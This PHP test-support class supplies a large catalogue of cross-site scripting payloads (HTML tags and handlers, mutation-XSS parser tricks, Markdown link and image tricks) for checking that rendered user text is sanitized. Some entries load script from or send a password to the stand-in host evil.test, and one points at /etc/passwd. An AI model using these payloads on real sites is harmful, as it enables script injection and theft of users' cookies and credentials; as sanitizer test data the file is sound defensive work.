<?php

namespace Tests\Support;

/**
 * Texts that try to run a script or to change the page they are shown in, by the ways known for it: the OWASP XSS filter
 * evasion cheat sheet, the HTML5 Security Cheat Sheet, mutation XSS (HTML that a second parser reads in another way) and
 * the ways that belong to Markdown (links, images, references, autolinks, code). Used wherever text of a person comes out
 * as HTML.
 */
final class XssPayloads
{
    /**
     * @return array<string, string>
     */
    public static function all(): array
    {
        return self::html() + self::mutation() + self::markdown();
    }

    /**
     * @return array<string, string>
     */
    public static function html(): array
    {
        return [
            'script' => '<script>alert(1)</script>',
            'script from elsewhere' => '<SCRIPT SRC=https://evil.test/xss.js></SCRIPT>',
            'script, mixed case' => '<ScRiPt>alert(1)</sCrIpT>',
            'script with junk after the name' => '<SCRIPT/XSS SRC="https://evil.test/xss.js"></SCRIPT>',
            'script not closed' => '<SCRIPT SRC=https://evil.test/xss.js?< B >',
            'script, protocol of the page' => '<SCRIPT SRC=//evil.test/.j>',
            'script in script' => '<scr<script>ipt>alert(1)</scr</script>ipt>',
            'double open brackets' => '<<SCRIPT>alert("XSS");//\<</SCRIPT>',
            'half open tag' => '<IMG SRC="`<javascript:alert>`(\'XSS\')"',
            'image that fails' => '<img src=x onerror=alert(1)>',
            'image that fails, quotes' => '"><img src=x onerror="alert(String.fromCharCode(88,83,83))">',
            'image with a script address' => '<IMG SRC="javascript:alert(\'XSS\');">',
            'image, script address in backticks' => '<IMG SRC=`javascript:alert("RSnake says, \'XSS\'")`>',
            'image, malformed' => '<IMG """><SCRIPT>alert("XSS")</SCRIPT>"\>',
            'image, decimal references' => '<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;>',
            'image, references without semicolons' => '<IMG SRC=&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097>',
            'image, hexadecimal references' => '<IMG SRC=&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29>',
            'image, tab inside' => "<IMG SRC=\"jav\tascript:alert('XSS');\">",
            'image, line break inside' => "<IMG SRC=\"jav&#x0A;ascript:alert('XSS');\">",
            'image, control characters before' => '<IMG SRC=" &#14;  javascript:alert(\'XSS\');">',
            'image, NUL inside' => "<IMG SRC=java\0script:alert(\"XSS\")>",
            'handler after a slash' => '<BODY onload!#$%&()*~+-_.,:;?@[/|\]^`=alert("XSS")>',
            'body' => '<BODY ONLOAD=alert(1)>',
            'body, background' => '<BODY BACKGROUND="javascript:alert(\'XSS\')">',
            'svg' => '<svg onload=alert(1)>',
            'svg, slashes for spaces' => '<svg/onload=alert(1)//',
            'svg, script inside' => '<svg><script>alert&#40;1&#41;</script></svg>',
            'svg, animated address' => '<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>x</text></a></svg>',
            'svg, foreign content' => '<svg><foreignObject><iframe srcdoc="<script>alert(1)</script>"></iframe></foreignObject></svg>',
            'svg, use' => '<svg><use href="data:image/svg+xml;base64,PHN2ZyBpZD0ieCI+PC9zdmc+#x"></use></svg>',
            'math' => '<math><mi xlink:href="data:x,<script>alert(1)</script>">x</mi></math>',
            'math with a link' => '<math href="javascript:alert(1)">x</math>',
            'iframe' => '<IFRAME SRC="javascript:alert(\'XSS\');"></IFRAME>',
            'iframe with its own page' => '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
            'iframe, handler' => '<IFRAME SRC=# onmouseover="alert(document.cookie)"></IFRAME>',
            'frameset' => '<FRAMESET><FRAME SRC="javascript:alert(\'XSS\');"></FRAMESET>',
            'object' => '<OBJECT TYPE="text/x-scriptlet" DATA="https://evil.test/scriptlet.html"></OBJECT>',
            'object, data address' => '<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="></object>',
            'embed' => '<EMBED SRC="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+" type="image/svg+xml" AllowScriptAccess="always"></EMBED>',
            'link to a style sheet' => '<LINK REL="stylesheet" HREF="javascript:alert(\'XSS\');">',
            'style' => '<STYLE>@import\'https://evil.test/xss.css\';</STYLE>',
            'style that closes itself' => '<style></style><img src=x onerror=alert(1)></style>',
            'style attribute' => '<DIV STYLE="background-image: url(javascript:alert(\'XSS\'))">x</DIV>',
            'style attribute over the page' => '<a href="https://evil.test" style="position:fixed;inset:0;z-index:9999">x</a>',
            'style with expression' => '<XSS STYLE="xss:expression(alert(\'XSS\'))">',
            'meta refresh' => '<META HTTP-EQUIV="refresh" CONTENT="0;url=javascript:alert(\'XSS\');">',
            'meta refresh, data address' => '<META HTTP-EQUIV="refresh" CONTENT="0;url=data:text/html base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg">',
            'base' => '<BASE HREF="javascript:alert(\'XSS\');//">',
            'form' => '<form action="javascript:alert(1)"><input type=submit value=ok></form>',
            'form that asks for a password' => '<form action="https://evil.test"><input name=password type=password><button>Sign in</button></form>',
            'button with its own action' => '<button formaction=javascript:alert(1)>x</button>',
            'input with focus' => '<input onfocus=alert(1) autofocus>',
            'input image' => '<INPUT TYPE="IMAGE" SRC="javascript:alert(\'XSS\');">',
            'select' => '<select onfocus=alert(1) autofocus><option>x</select>',
            'textarea' => '<textarea onfocus=alert(1) autofocus></textarea>',
            'keygen' => '<keygen autofocus onfocus=alert(1)>',
            'details' => '<details open ontoggle=alert(1)><summary>x</summary></details>',
            'video' => '<video><source onerror="alert(1)"></video>',
            'video, poster' => '<video poster=javascript:alert(1)//></video>',
            'audio' => '<audio src=x onerror=alert(1)></audio>',
            'marquee' => '<marquee onstart=alert(1)>x</marquee>',
            'dialog' => '<dialog open onclose=alert(1)>x</dialog>',
            'popover' => '<button popovertarget=x>x</button><div popover id=x onbeforetoggle=alert(1)>x</div>',
            'element of its own' => '<x-y onclick=alert(1) tabindex=1>x</x-y>',
            'animation handler' => '<style>@keyframes x{}</style><b style="animation-name:x" onanimationstart="alert(1)">x</b>',
            'link with a script address' => '<a href="javascript:alert(1)">x</a>',
            'link, references' => '<a href="&#x6a;avascript:alert(1)">x</a>',
            'link, named references' => '<a href="javascript&colon;alert&lpar;1&rpar;">x</a>',
            'link, line breaks' => "<a href=\"\x01java\nscript\r:alert(1)\">x</a>",
            'link, data address' => '<a href="data:text/html,<script>alert(1)</script>">x</a>',
            'link, handler' => '<a href="https://a.test" onclick="alert(1)">x</a>',
            'link with a name of the page' => '<a id=getElementById name=cookie href=cid:x>x</a>',
            'link that pings' => '<a href="https://a.test" ping="https://evil.test">x</a>',
            'comment' => '<!--<img src="--><img src=x onerror=alert(1)//">',
            'comment, closed by a bang' => '<!--><script>alert(1)</script-->',
            'conditional comment' => '<!--[if gte IE 4]><SCRIPT>alert(\'XSS\');</SCRIPT><![endif]-->',
            'server side include' => '<!--#exec cmd="/bin/echo \'<SCR\'"-->',
            'cdata' => '<![CDATA[<script>alert(1)</script>]]>',
            'processing instruction' => '<?xml-stylesheet href="javascript:alert(1)"?><img src=x onerror=alert(1)>',
            'doctype' => '<!DOCTYPE x [<!ENTITY y "<script>alert(1)</script>">]>&y;',
            'closing tag with an attribute' => '</a onmousemove="alert(1)">',
            'title' => '</TITLE><SCRIPT>alert("XSS");</SCRIPT>',
            'textarea closed' => '</textarea><script>alert(1)</script>',
            'attribute closed' => '" onmouseover="alert(1)" x="',
            'attribute closed, single quote' => '\' onmouseover=\'alert(1)\' x=\'',
            'references for the tag' => '&lt;script&gt;alert(1)&lt;/script&gt;',
            'references of references' => '&amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;',
            'full-width brackets' => '＜script＞alert(1)＜/script＞',
            'template of the frontend' => '{{constructor.constructor("alert(1)")()}}',
            'directive of the frontend' => '<div v-html="\'<img src=x onerror=alert(1)>\'" @click="alert(1)" :href="x">x</div>',
            'many ways at once' => 'jaVasCript:/*-/*`/*\`/*\'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e',
        ];
    }

    /**
     * HTML that means one thing to the parser of a sanitizer and another to the browser that shows its answer.
     *
     * @return array<string, string>
     */
    public static function mutation(): array
    {
        return [
            'noscript' => '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
            'math and style' => '<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>',
            'svg and style' => '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">',
            'math, table and style' => '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">',
            'template' => '<template><s><template><s><img src=x onerror=alert(1)>@shafigullin</s></template></s></template>',
            'listing' => '<listing>&lt;img src=1 onerror=alert(1)&gt;</listing>',
            'plaintext' => '<plaintext><img src=x onerror=alert(1)>',
            'xmp' => '<xmp><p title="</xmp><img src=x onerror=alert(1)>">',
            'noembed' => '<noembed><img title="</noembed><img src=x onerror=alert(1)>"></noembed>',
            'select' => '<select><style></select><img src=x onerror=alert(1)></style>',
            'backticks in an attribute' => '<img alt="``onload=alert(1)" src=x>',
            'annotation' => '<math><annotation-xml encoding="text/html"><style><img src=x onerror=alert(1)></style></annotation-xml></math>',
            'desc' => '<svg><desc><table><style><!--</style><img src=x onerror=alert(1)>-->',
            'nested forms' => '<form id=x><div></form><form id=y><input name=innerHTML></form>',
        ];
    }

    /**
     * @return array<string, string>
     */
    public static function markdown(): array
    {
        return [
            'md: script address' => '[a](javascript:alert(1))',
            'md: script address, mixed case' => '[a](JaVaScRiPt:alert(1))',
            'md: script address, spaces' => '[a](   javascript:alert(1)   )',
            'md: script address in brackets' => '[a](<javascript:alert(1)>)',
            'md: script address, tab' => "[a](java\tscript:alert(1))",
            'md: script address in brackets, tab' => "[a](<java\tscript:alert(1)>)",
            'md: script address, control character' => "[a](\x01javascript:alert(1))",
            'md: script address, references' => '[a](&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1))',
            'md: script address, named references' => '[a](java&Tab;script&colon;alert(1))',
            'md: script address, escapes' => '[a](javascript\:alert\(1\))',
            'md: script address, per cent' => '[a](javascript%3Aalert%281%29)',
            'md: script address, comment' => '[a](javascript://www.a.test%0Aalert(1))',
            'md: script address, invisible character' => "[a](java\u{200B}script:alert(1))",
            'md: script address, character for programs' => "[a](java\u{FDD0}script:alert(1))",
            'md: script address after a line break' => "[a](\njavascript:alert(1))",
            'md: vbscript' => '[a](vbscript:msgbox(1))',
            'md: data address' => '[a](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)',
            'md: data address of an image' => '[a](data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+)',
            'md: file address' => '[a](file:///etc/passwd)',
            'md: blob address' => '[a](blob:https://a.test/1)',
            'md: address of the protocol of the page' => '[a](//evil.test)',
            'md: backslashes for slashes' => '[a](https:\\\\evil.test)',
            'md: one slash' => '[a](https:/evil.test)',
            'md: view-source' => '[a](view-source:javascript:alert(1))',
            'md: feed' => '[a](feed:javascript:alert(1))',
            'md: address that closes the attribute' => '[a](https://a.test/"onmouseover="alert(1))',
            'md: address with a tag' => '[a](https://a.test/<script>alert(1)</script>)',
            'md: address with references for quotes' => '[a](https://a.test/&quot;onmouseover=&quot;alert(1))',
            'md: address with backticks' => '[a](https://a.test/``onmouseover=alert(1))',
            'md: mail address that closes the attribute' => '[a](mailto:a@b.test?subject="><script>alert(1)</script>)',
            'md: title that closes the attribute' => '[a](https://a.test "\"onmouseover=alert(1) x=\"")',
            'md: title with a tag' => '[a](https://a.test \'"><script>alert(1)</script>\')',
            'md: text with a tag' => '[<img src=x onerror=alert(1)>](https://a.test)',
            'md: text with code' => '[`<img src=x onerror=alert(1)>`](https://a.test)',
            'md: text with a link' => '[[a](javascript:alert(1))](https://a.test)',
            'md: attributes' => '[a](https://a.test){onclick=alert(1) .x #y style="position:fixed"}',
            'md: image, script address' => '![a](javascript:alert(1))',
            'md: image that closes the attribute' => '![a"onerror="alert(1)](https://a.test/x.png)',
            'md: image, title' => '![a](https://a.test/x.png "a\"onerror=alert(1)")',
            'md: image that reports who reads' => '![](https://evil.test/pixel.gif?who=1)',
            'md: reference, script address' => "[a]\n\n[a]: javascript:alert(1)",
            'md: reference that closes the attribute' => "[a][b]\n\n[b]: https://a.test \"onmouseover=alert(1)\"",
            'md: reference with a tag' => "[a]: <https://a.test/\"><script>alert(1)</script>>\n[a]",
            'md: autolink, script address' => '<javascript:alert(1)>',
            'md: autolink, data address' => '<data:text/html,alert(1)>',
            'md: autolink that closes the attribute' => '<https://a.test/"onmouseover="alert(1)>',
            'md: bare address that closes the attribute' => 'https://a.test/"onmouseover="alert(1)',
            'md: bare address with a tag' => 'https://a.test/<script>alert(1)</script>',
            'md: www address that closes the attribute' => 'www.a.test/\'onmouseover=\'alert(1)',
            'md: mail that closes the attribute' => 'a@b.test"onmouseover="alert(1)',
            'md: xmpp' => 'xmpp:a@b.test/x',
            'md: code' => '`<script>alert(1)</script>`',
            'md: code block' => "```\n<script>alert(1)</script>\n```",
            'md: code block, name that closes the attribute' => "```\"><script>alert(1)</script>\nx\n```",
            'md: code block, name with a handler' => "```js\" onmouseover=\"alert(1)\nx\n```",
            'md: code block that closes itself' => "```\n</code></pre><script>alert(1)</script>\n```",
            'md: tag around formatting' => '<b onclick=alert(1)>**a**</b>',
            'md: formatting around a tag' => '**<img src=x onerror=alert(1)>**',
            'md: formatting inside a tag' => '<img src=x one*rr*or=alert(1)>',
            'md: tag over lines' => "<img\nsrc=x\nonerror=alert(1)>",
            'md: tag over paragraphs' => "<div\n\nonclick=alert(1)>",
            'md: tag in a list' => "- a\n- <script>alert(1)</script>",
            'md: tag in a quote' => '> <script>alert(1)</script>',
            'md: tag in a numbered list' => "1. <svg onload=alert(1)>\n2\" onclick=alert(1). b",
            'md: heading' => '# <script>alert(1)</script>',
            'md: table' => "| a |\n| - |\n| <script>alert(1)</script> |",
            'md: escapes' => '\<script\>alert(1)\</script\>',
            'md: backslash before a quote' => 'https://a.test/\"onmouseover=alert(1)',
        ];
    }
}
